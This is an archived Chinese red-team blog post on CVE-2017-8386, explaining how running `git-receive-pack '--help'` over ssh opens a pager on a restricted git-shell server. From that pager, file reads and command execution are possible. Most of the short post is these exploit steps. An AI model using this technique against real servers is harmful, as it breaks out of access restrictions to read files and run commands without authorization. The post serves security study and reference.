---
title: Git Shell Bypass
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/CVE_2017_8386.html
published_at: '2017-05-11'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: '通过git读文件：12git-receive-pack ''--help'' #本地ssh git@remoteserver "git-receive-pack ''--help''" #远程服务器 打开以后按shift+e，然后输入要读的文件路径
  通过git执行命令：12git-receive-pack ''--help'' #...'
license: 版权归原作者所有
content_hash: sha256:e614d631b9a3bb36b5d20b2e05382c857f2e8372e35538fc47624f761cd3126b
---

> **原文标题**：Git Shell Bypass
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/CVE_2017_8386.html>
> **发布日期**：2017-05-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

通过git读文件：

```perl
git-receive-pack '--help' #本地
ssh git@remoteserver "git-receive-pack '--help'" #远程服务器
```

打开以后按shift+e，然后输入要读的文件路径

![2017051109004b08e7df-b09f-413e-9f52-acaf5ff9ee51.gif](./images/01.gif)

通过git执行命令：

```perl
git-receive-pack '--help' #本地
ssh git@remoteserver "git-receive-pack '--help'" #远程服务器
```

输入！后输入要执行的命令：

![123.gif](./images/02.gif)

详情：[戳我](https://insinuator.net/2017/05/git-shell-bypass-by-abusing-less-cve-2017-8386/)
